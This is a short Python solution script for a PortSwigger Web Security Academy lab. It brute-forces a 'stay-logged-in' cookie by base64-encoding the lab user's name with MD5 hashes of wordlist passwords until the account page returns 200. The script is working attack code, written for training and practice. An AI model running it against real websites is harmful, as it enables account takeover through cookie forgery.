"""Brute-forcing a stay-logged-in cookie.

Lab: https://portswigger.net/web-security/authentication/other-mechanisms/lab-brute-forcing-a-stay-logged-in-cookie
"""

import base64
import hashlib
from pathlib import Path

import requests

BASE = "https://LAB-ID.web-security-academy.net"  # fill with your live lab URL
# Shared candidate-password list at the repo root (reused across labs)
wordlist = Path(__file__).resolve().parents[1] / "password.txt"
passwords = wordlist.read_text(encoding="utf-8").splitlines()

for password in passwords:
    password_md5 = hashlib.md5(password.encode()).hexdigest()
    cookie = base64.b64encode(f"carlos:{password_md5}".encode()).decode()
    response = requests.get(
        f"{BASE}/my-account", cookies={"stay-logged-in": cookie}, allow_redirects=False
    )

    print(f"Trying password: {password} - Status code: {response.status_code}")

    if response.status_code == 200:
        print(f"Found password: {password}")

        break
